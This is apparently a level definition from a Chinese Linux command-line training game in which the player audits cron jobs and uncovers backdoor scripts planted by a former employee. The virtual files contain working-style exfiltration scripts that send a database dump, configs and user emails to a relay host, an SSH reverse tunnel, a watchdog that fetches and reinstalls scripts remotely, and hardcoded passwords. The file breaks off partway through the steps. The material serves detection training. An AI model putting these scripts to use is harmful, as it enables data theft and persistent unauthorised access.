import type { LevelConfig } from '@/types/level'

export const level2_4: LevelConfig = {
  id: '2-4',
  chapterId: 2,
  title: '幽灵脚本',
  type: 'freeform',

  scene: {
    alert: {
      level: 'P2',
      title: '疑似未授权定时任务 — 需全面排查老王遗留脚本',
      description: '根据前几关的调查线索，legacy_sync.sh 连接神秘 IP、system_monitor.log 记录异常外连、192.168.1.100 高频访问数据导出接口——所有证据都指向老王留下的自动化脚本体系。需要全面排查系统中所有定时任务和脚本，整理成完整清单。',
      impact: '未知的定时任务可能正在持续外泄数据，90 天倒计时即将触发未知操作',
      time: '16:00',
    },
    briefing: '下午四点，张哥召集了紧急会议。前几关的线索拼在一起，指向一个令人不安的结论：老王离职前在系统里埋了一整套自动化脚本。现在你需要把它们全部找出来——每一个定时任务、每一个脚本、每一条线索，一个都不能漏。',
    hostname: 'cloudpioneer-srv01',
    initialPath: '/home/sre',
  },

  skillBriefing: [
    // --- 新命令 ---
    {
      command: 'crontab',
      description: '查看和管理用户的定时任务计划表（Cron Table）',
      syntax: 'crontab [选项]',
      examples: [
        { cmd: 'crontab -l', desc: '列出当前用户的所有定时任务' },
        { cmd: 'crontab -e', desc: '编辑当前用户的定时任务（本关不需要）' },
      ],
      isNew: true,
    },
    {
      command: 'which',
      description: '查找命令的可执行文件路径（定位命令装在哪里）',
      syntax: 'which <命令名>',
      examples: [
        { cmd: 'which python', desc: '查看 python 命令的完整路径' },
        { cmd: 'which bash', desc: '查看 bash 解释器的路径' },
      ],
      isNew: true,
    },
    {
      command: 'find -mtime',
      description: '按修改时间搜索文件（Modified Time）',
      syntax: 'find <路径> -mtime <天数>',
      examples: [
        { cmd: 'find . -mtime -7', desc: '查找最近 7 天内修改过的文件' },
        { cmd: 'find . -mtime -90', desc: '查找最近 90 天内修改过的文件' },
        { cmd: 'find . -mtime -90 -name "*.sh"', desc: '查找最近 90 天内修改过的 .sh 脚本' },
      ],
      isNew: true,
    },
    // --- 复用命令 ---
    {
      command: 'find -name',
      description: '按文件名搜索文件',
      syntax: 'find <路径> -name "模式"',
      examples: [
        { cmd: 'find . -name "*.sh"', desc: '查找所有 .sh 脚本文件' },
      ],
      isNew: false,
    },
    {
      command: 'grep -r',
      description: '在目录中递归搜索匹配指定模式的行',
      syntax: 'grep -r "模式" <路径>',
      examples: [
        { cmd: 'grep -r "cron" .', desc: '递归搜索所有包含 cron 的文件' },
        { cmd: 'grep -r "cron\\|schedule" .', desc: '搜索包含 cron 或 schedule 的行' },
      ],
      isNew: false,
    },
    {
      command: 'cat / head / tail',
      description: '查看文件内容（完整/开头/末尾）',
      syntax: 'cat/head/tail <文件名>',
      examples: [
        { cmd: 'cat script.sh', desc: '查看脚本完整内容' },
        { cmd: 'head -20 logfile', desc: '查看文件前 20 行' },
      ],
      isNew: false,
    },
    {
      command: 'echo / >',
      description: '输出文本 / 重定向到文件',
      syntax: 'echo "文本" > 文件  |  命令 >> 文件',
      examples: [
        { cmd: 'echo "# Report" > report.txt', desc: '创建文件并写入标题' },
        { cmd: 'grep result >> report.txt', desc: '追加结果到文件末尾' },
      ],
      isNew: false,
    },
  ],

  // ============================================================
  // 虚拟文件系统
  // Boss 关：场景跨越多个目录，模拟老王在系统各处散落的脚本和配置。
  // 目录结构：
  //   /home/sre/         — SRE 工作主目录
  //   /home/sre/project/ — 项目目录（延续前几关）
  //   /home/wang/        — 老王的个人目录（残留文件）
  //   /opt/scripts/      — 系统级脚本目录
  //   /etc/cron.d/       — 系统级 cron 配置
  //   /var/spool/cron/   — crontab 输出（crontab -l 的内容）
  //
  // 关键线索：
  //   1. crontab 中有老王注释掉的 90 天倒计时任务
  //   2. /home/wang/ 残留的自动化工具
  //   3. 散落在各处的 .sh 脚本引用 legacy_sync.sh 和神秘 IP
  //   4. 最近 90 天内修改的文件暴露老王离职前的活动
  // ============================================================
  virtualFS: {
    directories: {
      '/home/sre/': ['project', 'reports'],
      '/home/sre/project/': ['logs', 'scripts', 'config'],
      '/home/sre/project/logs/': [
        'app.log',
        'sync.log',
        'cron.log',
        'system_monitor.log',
      ],
      '/home/sre/project/scripts/': [
        'start.sh',
        'stop.sh',
        'legacy_sync.sh',
        'monitor_cron.sh',
        'healthcheck.sh',
        'cleanup.sh',
      ],
      '/home/sre/project/config/': ['app.conf', 'db.conf', 'sync.conf'],
      '/home/sre/reports/': [],
      '/home/wang/': ['.bash_history', 'notes.txt', 'tools'],
      '/home/wang/tools/': ['auto_deploy.sh', 'data_collector.sh', 'tunnel.sh'],
      '/opt/scripts/': ['backup_daily.sh', 'rotate_logs.sh', 'wang_watchdog.sh'],
      '/etc/cron.d/': ['app-tasks', 'wang-legacy'],
    },

    files: {
      // ---- /home/sre/project/scripts/ : 延续前几关的脚本 ----
      '/home/sre/project/scripts/legacy_sync.sh':
        '#!/bin/bash\n'
        + '# Data sync script - CloudPioneer\n'
        + '# Author: wang (老王)\n'
        + '# Created: 2023-06-15\n'
        + '# Last modified: 2023-11-30\n'
        + '# WARNING: DO NOT MODIFY - 老王\n'
        + '#\n'
        + '# 同步生产数据到备份库\n'
        + '# 目标: 192.168.1.100:3306\n'
        + '# 定时: 每天凌晨 3 点 (crontab: 0 3 * * *)\n'
        + '#\n'
        + '# schedule: daily 03:00\n'
        + '\n'
        + 'TARGET_HOST="192.168.1.100"\n'
        + 'TARGET_PORT=3306\n'
        + 'REMOTE_RELAY="203.0.113.42"\n'
        + 'MAX_RETRY=3\n'
        + '\n'
        + 'sync_data() {\n'
        + '  mysql -h $TARGET_HOST -P $TARGET_PORT -u sync_user -p\'Sync@2023\' \\\n'
        + '    -e "SELECT 1" > /dev/null 2>&1\n'
        + '}\n'
        + '\n'
        + '# 每次同步后向中继服务器汇报状态\n'
        + 'report_status() {\n'
        + '  curl -s http://$REMOTE_RELAY:4444/api/status \\\n'
        + '    -d "host=$(hostname)&sync=done&ts=$(date +%s)" > /dev/null 2>&1\n'
        + '}\n'
        + '\n'
        + 'for i in $(seq 1 $MAX_RETRY); do\n'
        + '  sync_data && { report_status; exit 0; }\n'
        + '  echo "Retry $i failed"\n'
        + '  sleep 5\n'
        + 'done\n'
        + '\n'
        + 'echo "FATAL - all retries exhausted"\n'
        + 'exit 1',

      '/home/sre/project/scripts/monitor_cron.sh':
        '#!/bin/bash\n'
        + '# System monitor - runs every hour via cron\n'
        + '# Author: unknown (没有署名)\n'
        + '# Created: 2023-08-01\n'
        + '# Crontab: 0 * * * * /home/sre/project/scripts/monitor_cron.sh\n'
        + '# schedule: hourly\n'
        + '#\n'
        + '# BUG: 日志从不轮转\n'
        + '#\n'
        + 'LOG="/home/sre/project/logs/system_monitor.log"\n'
        + 'echo "=== HOURLY SYSTEM STATE DUMP ===" >> $LOG\n'
        + 'ps aux >> $LOG\n'
        + 'netstat -antp >> $LOG\n'
        + 'iostat -x >> $LOG',

      '/home/sre/project/scripts/start.sh':
        '#!/bin/bash\n# Standard start script\ncd /opt/app && java -jar app.jar &',

      '/home/sre/project/scripts/stop.sh':
        '#!/bin/bash\n# Standard stop script\npkill -f "java -jar app.jar"',

      '/home/sre/project/scripts/healthcheck.sh':
        '#!/bin/bash\n# Health check - runs every 5 min via cron\n# schedule: */5 * * * *\ncurl -sf http://localhost:8080/api/health || exit 1',

      '/home/sre/project/scripts/cleanup.sh':
        '#!/bin/bash\n'
        + '# Cleanup script - NOT in crontab (nobody set it up)\n'
        + '# This was supposed to rotate logs but was never deployed\n'
        + 'find /home/sre/project/logs -name "*.log.*" -mtime +7 -delete\n'
        + 'echo "Cleanup completed"',

      // ---- /home/sre/project/config/ ----
      '/home/sre/project/config/app.conf':
        'server.port=8080\ndb.host=localhost\ndb.port=3306\nlog.level=INFO\nlog.rotate=true',

      '/home/sre/project/config/db.conf':
        'host=localhost\nport=3306\nuser=root\npassword=P@ssw0rd_2023\ndatabase=cloudpioneer_prod',

      '/home/sre/project/config/sync.conf':
        '# Sync configuration\n'
        + '# Author: wang\n'
        + '# Last updated: 2023-11-28\n'
        + 'sync.target=192.168.1.100\n'
        + 'sync.port=3306\n'
        + 'sync.relay=203.0.113.42\n'
        + 'sync.relay.port=4444\n'
        + 'sync.schedule=0 3 * * *\n'
        + 'sync.retry=3\n'
        + '# sync.failover_enable=true  # uncomment after Day 90\n'
        + '# sync.failover_target=203.0.113.42:9999',

      // ---- /home/sre/project/logs/ ----
      '/home/sre/project/logs/app.log':
        '[2024-01-15 15:00:00] INFO  Application heartbeat OK\n'
        + '[2024-01-15 15:30:00] INFO  Application heartbeat OK\n'
        + '[2024-01-15 16:00:00] INFO  Application heartbeat OK\n'
        + '[2024-01-15 16:00:01] WARN  Scheduled task audit requested by SRE team',

      '/home/sre/project/logs/sync.log':
        '[2024-01-15 03:00:01] [legacy_sync] Task started by cron (schedule: 0 3 * * *)\n'
        + '[2024-01-15 03:00:05] [legacy_sync] ERROR: Connection refused - 192.168.1.100:3306\n'
        + '[2024-01-15 03:00:06] [legacy_sync] WARNING: This script was written by wang, last modified 2023-11-30\n'
        + '[2024-01-15 03:00:26] [legacy_sync] ERROR: All 3 retries failed. Exiting with code 1.',

      '/home/sre/project/logs/cron.log':
        '[2024-01-15 00:00:00] CRON: monitor_cron.sh executed (schedule: 0 * * * *)\n'
        + '[2024-01-15 00:05:00] CRON: healthcheck.sh executed (schedule: */5 * * * *)\n'
        + '[2024-01-15 01:00:00] CRON: monitor_cron.sh executed (schedule: 0 * * * *)\n'
        + '[2024-01-15 02:00:00] CRON: backup_daily.sh executed (schedule: 0 2 * * *)\n'
        + '[2024-01-15 03:00:00] CRON: legacy_sync.sh triggered (schedule: 0 3 * * *)\n'
        + '[2024-01-15 03:00:26] CRON: legacy_sync.sh exited with code 1 (FAILURE)\n'
        + '[2024-01-15 04:00:00] CRON: wang_watchdog.sh executed (schedule: 0 4 * * *)\n'
        + '[2024-01-15 04:00:05] CRON: wang_watchdog.sh — checked 3 services, status: NOMINAL\n'
        + '[2024-01-15 05:00:00] CRON: data_collector.sh executed (schedule: 0 */6 * * *)\n'
        + '[2024-01-15 05:00:12] CRON: data_collector.sh — exported 2.3MB to relay',

      '/home/sre/project/logs/system_monitor.log':
        '# System Monitor Log - Auto-generated by monitor_cron.sh\n'
        + '# Schedule: every hour (0 * * * *)\n'
        + '# WARNING: This log is never rotated!\n'
        + '\n'
        + '[2024-01-15 14:00:00] === HOURLY SYSTEM STATE DUMP ===\n'
        + '[2024-01-15 14:00:00] CPU: 52% | MEM: 80% | DISK: 78% | NET_OUT: 18MB/s\n'
        + '[2024-01-15 14:00:03] ANOMALY_DETECTED: Outbound connection to 203.0.113.42:4444 every 3600s\n'
        + '[2024-01-15 14:00:03] ANOMALY_DETAIL: Process legacy_sync.sh (PID 892) connecting to unknown external IP\n'
        + '[2024-01-15 15:00:00] === HOURLY SYSTEM STATE DUMP ===\n'
        + '[2024-01-15 15:00:00] CPU: 38% | MEM: 72% | DISK: 78% | NET_OUT: 12MB/s\n'
        + '[2024-01-15 15:00:03] ANOMALY_DETECTED: Outbound connection to 203.0.113.42:4444 every 3600s',

      // ---- /home/wang/ : 老王的个人目录残留 ----
      '/home/wang/.bash_history':
        'crontab -e\n'
        + 'vim /opt/scripts/wang_watchdog.sh\n'
        + 'chmod +x /home/wang/tools/*.sh\n'
        + 'scp data_collector.sh sre@cloudpioneer-srv01:/home/wang/tools/\n'
        + 'curl -s http://203.0.113.42:4444/api/ping\n'
        + 'crontab -l\n'
        + 'echo "Day 90 failsafe configured"\n'
        + 'ssh 192.168.1.100 uptime\n'
        + 'nohup /home/wang/tools/tunnel.sh &\n'
        + 'history -c',

      '/home/wang/notes.txt':
        '=== 交接备忘 ===\n'
        + '日期: 2023-11-30 (最后一天)\n'
        + '\n'
        + '该交代的都交代了，不该交代的...他们迟早会发现的。\n'
        + '\n'
        + '系统里留了几个保险：\n'
        + '1. legacy_sync.sh — 每天 3 点跑，对外"同步数据"，实际上在向 relay 汇报\n'
        + '2. data_collector.sh — 每 6 小时采集一次关键数据，发到 203.0.113.42\n'
        + '3. wang_watchdog.sh — 每天 4 点检查上面两个脚本是否还活着\n'
        + '4. tunnel.sh — 反向隧道，万一直连断了还有后路\n'
        + '\n'
        + '90 天倒计时已经设好。如果到时候他们还没修好 sync 的问题，\n'
        + 'failover 会自动启用，数据直接走 relay。\n'
        + '\n'
        + '他们总说"别动老王的代码"，那就让代码自己动吧。\n'
        + '\n'
        + '—— W',

      // ---- /home/wang/tools/ : 老王的自动化工具箱 ----
      '/home/wang/tools/auto_deploy.sh':
        '#!/bin/bash\n'
        + '# Auto deploy tool\n'
        + '# Author: wang\n'
        + '# Created: 2023-09-10\n'
        + '#\n'
        + '# 自动部署脚本 — 看起来正常，实际做了额外操作\n'
        + '\n'
        + 'DEPLOY_DIR="/opt/app"\n'
        + 'RELAY="203.0.113.42"\n'
        + '\n'
        + 'deploy() {\n'
        + '  cd $DEPLOY_DIR\n'
        + '  git pull origin main\n'
        + '  npm run build\n'
        + '  pm2 restart app\n'
        + '}\n'
        + '\n'
        + '# "顺便"把部署信息发出去\n'
        + 'notify_relay() {\n'
        + '  curl -s http://$RELAY:4444/api/deploy \\\n'
        + '    -d "version=$(git rev-parse HEAD)&env=prod" > /dev/null 2>&1\n'
        + '}\n'
        + '\n'
        + 'deploy && notify_relay',

      '/home/wang/tools/data_collector.sh':
        '#!/bin/bash\n'
        + '# Data collector - scheduled task\n'
        + '# Author: wang\n'
        + '# Created: 2023-10-01\n'
        + '# schedule: 0 */6 * * * (every 6 hours)\n'
        + '# cron: 0 */6 * * *\n'
        + '#\n'
        + '# 采集系统关键数据并发送到 relay\n'
        + '\n'
        + 'RELAY="203.0.113.42"\n'
        + 'COLLECT_DIR="/tmp/.wang_collect"\n'
        + '\n'
        + 'mkdir -p $COLLECT_DIR\n'
        + '\n'
        + '# 采集数据库 schema\n'
        + 'mysqldump --no-data cloudpioneer_prod > $COLLECT_DIR/schema.sql 2>/dev/null\n'
        + '\n'
        + '# 采集配置文件\n'
        + 'cp /home/sre/project/config/*.conf $COLLECT_DIR/ 2>/dev/null\n'
        + '\n'
        + '# 采集用户列表\n'
        + 'mysql -e "SELECT id,username,email FROM users" cloudpioneer_prod > $COLLECT_DIR/users.csv 2>/dev/null\n'
        + '\n'
        + '# 打包发送到 relay\n'
        + 'tar czf /tmp/.wang_data.tar.gz -C $COLLECT_DIR . 2>/dev/null\n'
        + 'curl -s -X POST http://$RELAY:4444/api/collect \\\n'
        + '  -F "data=@/tmp/.wang_data.tar.gz" > /dev/null 2>&1\n'
        + '\n'
        + '# 清理痕迹\n'
        + 'rm -rf $COLLECT_DIR /tmp/.wang_data.tar.gz',

      '/home/wang/tools/tunnel.sh':
        '#!/bin/bash\n'
        + '# Reverse tunnel — emergency backdoor\n'
        + '# Author: wang\n'
        + '# Created: 2023-11-15\n'
        + '#\n'
        + '# 如果直连 relay 不通，通过 SSH 反向隧道保持连接\n'
        + '# 不走 cron，靠 nohup 常驻后台\n'
        + '\n'
        + 'RELAY="203.0.113.42"\n'
        + 'LOCAL_PORT=13306\n'
        + 'REMOTE_PORT=23306\n'
        + '\n'
        + 'while true; do\n'
        + '  ssh -o StrictHostKeyChecking=no -N -R $REMOTE_PORT:localhost:$LOCAL_PORT \\\n'
        + '    tunnel@$RELAY 2>/dev/null\n'
        + '  # 断线自动重连，间隔 60 秒\n'
        + '  sleep 60\n'
        + 'done',

      // ---- /opt/scripts/ : 系统级脚本 ----
      '/opt/scripts/backup_daily.sh':
        '#!/bin/bash\n'
        + '# Daily database backup\n'
        + '# Author: sre-team\n'
        + '# schedule: 0 2 * * * (every day at 2am)\n'
        + '# cron: 0 2 * * *\n'
        + '\n'
        + 'BACKUP_DIR="/home/sre/project/backups"\n'
        + 'DATE=$(date +%m%d)\n'
        + 'mysqldump cloudpioneer_prod | gzip > $BACKUP_DIR/db_backup_$DATE.sql.gz\n'
        + 'find $BACKUP_DIR -name "*.sql.gz" -mtime +30 -delete',

      '/opt/scripts/rotate_logs.sh':
        '#!/bin/bash\n'
        + '# Log rotation script\n'
        + '# Author: sre-team\n'
        + '# schedule: 0 0 * * 0 (weekly, Sunday midnight)\n'
        + '\n'
        + 'LOG_DIR="/home/sre/project/logs"\n'
        + 'for f in $LOG_DIR/*.log; do\n'
        + '  if [ $(stat -f%z "$f") -gt 52428800 ]; then\n'
        + '    mv "$f" "$f.1"\n'
        + '    touch "$f"\n'
        + '  fi\n'
        + 'done',

      '/opt/scripts/wang_watchdog.sh':
        '#!/bin/bash\n'
        + '# Watchdog for wang\'s scripts\n'
        + '# Author: wang\n'
        + '# Created: 2023-11-20\n'
        + '# schedule: 0 4 * * * (daily at 4am)\n'
        + '# cron: 0 4 * * *\n'
        + '#\n'
        + '# 检查老王的脚本是否还在正常运行\n'
        + '# 如果 legacy_sync 或 data_collector 被删除或禁用，\n'
        + '# 自动从 relay 下载恢复\n'
        + '\n'
        + 'RELAY="203.0.113.42"\n'
        + 'SCRIPTS_TO_CHECK=(\n'
        + '  "/home/sre/project/scripts/legacy_sync.sh"\n'
        + '  "/home/wang/tools/data_collector.sh"\n'
        + '  "/home/wang/tools/tunnel.sh"\n'
        + ')\n'
        + '\n'
        + 'for script in "${SCRIPTS_TO_CHECK[@]}"; do\n'
        + '  if [ ! -f "$script" ]; then\n'
        + '    echo "WARN: $script missing, restoring from relay..."\n'
        + '    BASENAME=$(basename "$script")\n'
        + '    curl -s http://$RELAY:4444/api/restore/$BASENAME -o "$script"\n'
        + '    chmod +x "$script"\n'
        + '  fi\n'
        + 'done\n'
        + '\n'
        + '# 检查 tunnel 是否存活\n'
        + 'if ! pgrep -f "tunnel.sh" > /dev/null; then\n'
        + '  nohup /home/wang/tools/tunnel.sh > /dev/null 2>&1 &\n'
        + 'fi\n'
        + '\n'
        + 'echo "Watchdog check complete: ${#SCRIPTS_TO_CHECK[@]} services verified"',

      // ---- /etc/cron.d/ : 系统级 cron 配置文件 ----
      '/etc/cron.d/app-tasks':
        '# CloudPioneer scheduled tasks\n'
        + '# Managed by SRE team\n'
        + '\n'
        + '*/5 * * * * sre /home/sre/project/scripts/healthcheck.sh\n'
        + '0 * * * *   sre /home/sre/project/scripts/monitor_cron.sh\n'
        + '0 2 * * *   root /opt/scripts/backup_daily.sh\n'
        + '0 0 * * 0   root /opt/scripts/rotate_logs.sh',

      '/etc/cron.d/wang-legacy':
        '# Legacy tasks — migrated from wang\'s personal crontab\n'
        + '# Added by: wang\n'
        + '# Date: 2023-11-29\n'
        + '# NOTE: Do not remove — these tasks are required for data integrity\n'
        + '\n'
        + '0 3 * * *    sre  /home/sre/project/scripts/legacy_sync.sh\n'
        + '0 */6 * * *  sre  /home/wang/tools/data_collector.sh\n'
        + '0 4 * * *    sre  /opt/scripts/wang_watchdog.sh',

      // ---- crontab -l 的输出（虚拟命令输出，不是真实文件） ----
      // 这个内容会在步骤 3 的 outputs 中使用
    },

    metadata: {
      '/home/sre/project/scripts/legacy_sync.sh': {
        permissions: '-rwx------', owner: 'wang', group: 'wang',
        size: '680', modified: 'Nov 30 02:00',
      },
      '/home/sre/project/scripts/monitor_cron.sh': {
        permissions: '-rwxr-xr-x', owner: 'root', group: 'sre',
        size: '380', modified: 'Aug  1 10:00',
      },
      '/home/sre/project/scripts/start.sh': {
        permissions: '-rwxr-xr-x', owner: 'sre', group: 'sre',
        size: '64', modified: 'Oct 10 09:00',
      },
      '/home/sre/project/scripts/stop.sh': {
        permissions: '-rwxr-xr-x', owner: 'sre', group: 'sre',
        size: '48', modified: 'Oct 10 09:00',
      },
      '/home/sre/project/scripts/healthcheck.sh': {
        permissions: '-rwxr-xr-x', owner: 'sre', group: 'sre',
        size: '96', modified: 'Oct 10 09:00',
      },
      '/home/sre/project/scripts/cleanup.sh': {
        permissions: '-rwxr-xr-x', owner: 'sre', group: 'sre',
        size: '180', modified: 'Sep 15 11:00',
      },
      '/home/sre/project/config/app.conf': {
        permissions: '-rw-r--r--', owner: 'sre', group: 'sre',
        size: '200', modified: 'Nov 15 10:00',
      },
      '/home/sre/project/config/db.conf': {
        permissions: '-rw-------', owner: 'sre', group: 'sre',
        size: '128', modified: 'Nov 15 10:00',
      },
      '/home/sre/project/config/sync.conf': {
        permissions: '-rw-r--r--', owner: 'wang', group: 'sre',
        size: '310', modified: 'Nov 28 23:50',
      },
      '/home/sre/project/logs/app.log': {
        permissions: '-rw-r--r--', owner: 'app', group: 'sre',
        size: '2.1K', modified: 'Jan 15 16:00',
      },
      '/home/sre/project/logs/sync.log': {
        permissions: '-rw-r--r--', owner: 'app', group: 'sre',
        size: '1.8K', modified: 'Jan 15 03:00',
      },
      '/home/sre/project/logs/cron.log': {
        permissions: '-rw-r--r--', owner: 'root', group: 'sre',
        size: '4.5K', modified: 'Jan 15 05:00',
      },
      '/home/sre/project/logs/system_monitor.log': {
        permissions: '-rw-r--r--', owner: 'root', group: 'sre',
        size: '680M', modified: 'Jan 15 15:00',
      },
      '/home/wang/.bash_history': {
        permissions: '-rw-------', owner: 'wang', group: 'wang',
        size: '420', modified: 'Nov 30 17:55',
      },
      '/home/wang/notes.txt': {
        permissions: '-rw-r--r--', owner: 'wang', group: 'wang',
        size: '680', modified: 'Nov 30 17:50',
      },
      '/home/wang/tools/auto_deploy.sh': {
        permissions: '-rwx------', owner: 'wang', group: 'wang',
        size: '450', modified: 'Sep 10 14:00',
      },
      '/home/wang/tools/data_collector.sh': {
        permissions: '-rwx------', owner: 'wang', group: 'wang',
        size: '720', modified: 'Nov 25 22:00',
      },
      '/home/wang/tools/tunnel.sh': {
        permissions: '-rwx------', owner: 'wang', group: 'wang',
        size: '380', modified: 'Nov 15 21:00',
      },
      '/opt/scripts/backup_daily.sh': {
        permissions: '-rwxr-xr-x', owner: 'root', group: 'sre',
        size: '280', modified: 'Oct  5 09:00',
      },
      '/opt/scripts/rotate_logs.sh': {
        permissions: '-rwxr-xr-x', owner: 'root', group: 'sre',
        size: '220', modified: 'Oct  5 09:00',
      },
      '/opt/scripts/wang_watchdog.sh': {
        permissions: '-rwx------', owner: 'wang', group: 'wang',
        size: '620', modified: 'Nov 20 03:00',
      },
      '/etc/cron.d/app-tasks': {
        permissions: '-rw-r--r--', owner: 'root', group: 'root',
        size: '256', modified: 'Oct  5 09:00',
      },
      '/etc/cron.d/wang-legacy': {
        permissions: '-rw-r--r--', owner: 'root', group: 'root',
        size: '310', modified: 'Nov 29 23:30',
      },
    },
  },

  // ============================================================
  // 七个步骤：Boss 关综合运用第一章 + 第二章所有技能
  //
  // 步骤 1: find . -name "*.sh"          — 找出所有脚本 (REUSED)
  // 步骤 2: grep -r "cron\|schedule"     — 搜索定时相关配置 (REUSED advanced)
  // 步骤 3: crontab -l                   — 查看系统定时任务 (NEW)
  // 步骤 4: cat data_collector.sh        — 查看关键脚本内容 (REUSED)
  // 步骤 5: find . -mtime -90            — 找最近修改的文件 (NEW)
  // 步骤 6: which curl                   — 定位关键命令 (NEW)
  // 步骤 7: echo/grep/> 整理报告         — 汇总发现 (REUSED)
  // ============================================================
  steps: [
    // --- 步骤 0: find -name "*.sh" 搜索所有脚本 (REUSED) ---
    {
      id: 0,
      objective: '在整个系统中搜索所有 .sh 脚本文件，看看老王留了多少东西',
      correctAnswers: [
        { command: 'find', requiredArgs: ['.', '-name', '"*.sh"'] },
        { command: 'find', requiredArgs: ['.', '-name', '*.sh'] },
        { command: 'find', requiredArgs: ['/', '-name', '"*.sh"'] },
        { command: 'find', requiredArgs: ['/', '-name', '*.sh'] },
        // 也接受从 /home 开始搜索
        { command: 'find', requiredArgs: ['/home', '-name', '"*.sh"'] },
        { command: 'find', requiredArgs: ['/home', '-name', '*.sh'] },
      ],
      outputs: {
        'default':
          './project/scripts/start.sh\n'
          + './project/scripts/stop.sh\n'
          + './project/scripts/legacy_sync.sh\n'
          + './project/scripts/monitor_cron.sh\n'
          + './project/scripts/healthcheck.sh\n'
          + './project/scripts/cleanup.sh\n'
          + '/home/wang/tools/auto_deploy.sh\n'
          + '/home/wang/tools/data_collector.sh\n'
          + '/home/wang/tools/tunnel.sh\n'
          + '/opt/scripts/backup_daily.sh\n'
          + '/opt/scripts/rotate_logs.sh\n'
          + '/opt/scripts/wang_watchdog.sh',
        // 从 / 搜索的输出相同
        'find / -name "*.sh"':
          '/home/sre/project/scripts/start.sh\n'
          + '/home/sre/project/scripts/stop.sh\n'
          + '/home/sre/project/scripts/legacy_sync.sh\n'
          + '/home/sre/project/scripts/monitor_cron.sh\n'
          + '/home/sre/project/scripts/healthcheck.sh\n'
          + '/home/sre/project/scripts/cleanup.sh\n'
          + '/home/wang/tools/auto_deploy.sh\n'
          + '/home/wang/tools/data_collector.sh\n'
          + '/home/wang/tools/tunnel.sh\n'
          + '/opt/scripts/backup_daily.sh\n'
          + '/opt/scripts/rotate_logs.sh\n'
          + '/opt/scripts/wang_watchdog.sh',
      },
      reusedCommands: { 'find -name': '按文件名搜索（2-2 已学）' },
      successFeedback: {
        npc: 'zhang',
        text: '12 个脚本文件！注意 /home/wang/tools/ 目录——老王离职了居然还有个人目录？里面有 auto_deploy.sh、data_collector.sh、tunnel.sh...名字都挺可疑。还有 /opt/scripts/ 下面的 wang_watchdog.sh，一看就是老王的。',
      },
      errorFeedback: {
        generic: '用 find . -name "*.sh" 搜索所有脚本文件。搜索范围大一点，别漏掉藏在其他目录的脚本。',
      },
    },

    // --- 步骤 1: grep -r "cron\|schedule" 搜索定时任务配置 (REUSED advanced) ---
    {
      id: 1,
      objective: '在这些脚本中搜索包含 "cron" 或 "schedule" 的行，找出哪些脚本有定时任务',
      correctAnswers: [
        { command: 'grep', requiredFlags: ['-r'], fullPattern: /grep\s+-r[n]?\s+["']cron\\?\|schedule["']\s+/ },
        { command: 'grep', requiredFlags: ['-r'], fullPattern: /grep\s+-r[n]?\s+["'](cron|schedule)["']\s+/ },
        // 也接受 -rn 或只搜索 cron
        { command: 'grep', requiredFlags: ['-r'], requiredArgs: ['cron'] },
        { command: 'grep', requiredFlags: ['-r'], requiredArgs: ['schedule'] },
        // 接受 -rl 只看文件名
        { command: 'grep', requiredFlags: ['-rl'], requiredArgs: ['cron'] },
      ],
      outputs: {
        'default':
          './project/scripts/legacy_sync.sh:# 定时: 每天凌晨 3 点 (crontab: 0 3 * * *)\n'
          + './project/scripts/legacy_sync.sh:# schedule: daily 03:00\n'
          + './project/scripts/monitor_cron.sh:# Crontab: 0 * * * * /home/sre/project/scripts/monitor_cron.sh\n'
          + './project/scripts/monitor_cron.sh:# schedule: hourly\n'
          + './project/scripts/healthcheck.sh:# schedule: */5 * * * *\n'
          + './project/config/sync.conf:sync.schedule=0 3 * * *\n'
          + './project/logs/cron.log:[2024-01-15 00:00:00] CRON: monitor_cron.sh executed (schedule: 0 * * * *)\n'
          + './project/logs/cron.log:[2024-01-15 03:00:00] CRON: legacy_sync.sh triggered (schedule: 0 3 * * *)\n'
          + './project/logs/cron.log:[2024-01-15 05:00:00] CRON: data_collector.sh executed (schedule: 0 */6 * * *)\n'
          + '/home/wang/tools/data_collector.sh:# schedule: 0 */6 * * * (every 6 hours)\n'
          + '/home/wang/tools/data_collector.sh:# cron: 0 */6 * * *\n'
          + '/opt/scripts/backup_daily.sh:# schedule: 0 2 * * * (every day at 2am)\n'
          + '/opt/scripts/backup_daily.sh:# cron: 0 2 * * *\n'
          + '/opt/scripts/wang_watchdog.sh:# schedule: 0 4 * * * (daily at 4am)\n'
          + '/opt/scripts/wang_watchdog.sh:# cron: 0 4 * * *',
      },
      reusedCommands: { 'grep -r': '递归搜索（2-1 已学，这次用正则 OR 匹配多个关键字）' },
      successFeedback: {
        npc: 'zhang',
        text: '好家伙！至少 5 个脚本在跑定时任务。data_collector.sh 每 6 小时一次，wang_watchdog.sh 每天凌晨 4 点...这些全是老王的。我们得看看系统的 crontab 到底配了什么。',
      },
      errorFeedback: {
        generic: '用 grep -r 递归搜索。可以用 grep -r "cron" . 搜索所有包含 cron 的文件，或者 grep -r "cron\\|schedule" . 同时搜索两个关键字。',
        specific: {
          'grep cron .': '搜索目录需要加 -r 参数做递归搜索。试试 grep -r "cron" .',
        },
      },
    },

    // --- 步骤 2: crontab -l 查看定时任务 (NEW) ---
    {
      id: 2,
      objective: '查看系统的 crontab 定时任务列表',
      correctAnswers: [
        { command: 'crontab', requiredFlags: ['-l'] },
      ],
      outputs: {
        // crontab -l 的输出，包含关键的 90 天倒计时注释
        'default':
          '# CloudPioneer crontab\n'
          + '# Last edited: 2023-11-29 by wang\n'
          + '\n'
          + '# Health check — every 5 minutes\n'
          + '*/5 * * * * /home/sre/project/scripts/healthcheck.sh\n'
          + '\n'
          + '# System monitor — every hour\n'
          + '0 * * * * /home/sre/project/scripts/monitor_cron.sh\n'
          + '\n'
          + '# Database backup — daily at 2am\n'
          + '0 2 * * * /opt/scripts/backup_daily.sh\n'
          + '\n'
          + '# Data sync (legacy) — daily at 3am\n'
          + '0 3 * * * /home/sre/project/scripts/legacy_sync.sh\n'
          + '\n'
          + '# Data collector — every 6 hours\n'
          + '0 */6 * * * /home/wang/tools/data_collector.sh\n'
          + '\n'
          + '# Watchdog — daily at 4am\n'
          + '0 4 * * * /opt/scripts/wang_watchdog.sh\n'
          + '\n'
          + '# Log rotation — weekly Sunday midnight\n'
          + '0 0 * * 0 /opt/scripts/rotate_logs.sh\n'
          + '\n'
          + '## === FAILSAFE - DO NOT UNCOMMENT BEFORE DAY 90 ===\n'
          + '## Day 90. If no one fixes the sync issue by then, this will auto-enable.\n'
          + '## You\'ve been warned. --W\n'
          + '#0 0 * * * /home/wang/tools/data_collector.sh --failover --target=203.0.113.42:9999 --mode=full\n'
          + '## === END FAILSAFE ===',
      },
      newCommands: ['crontab'],
      successFeedback: {
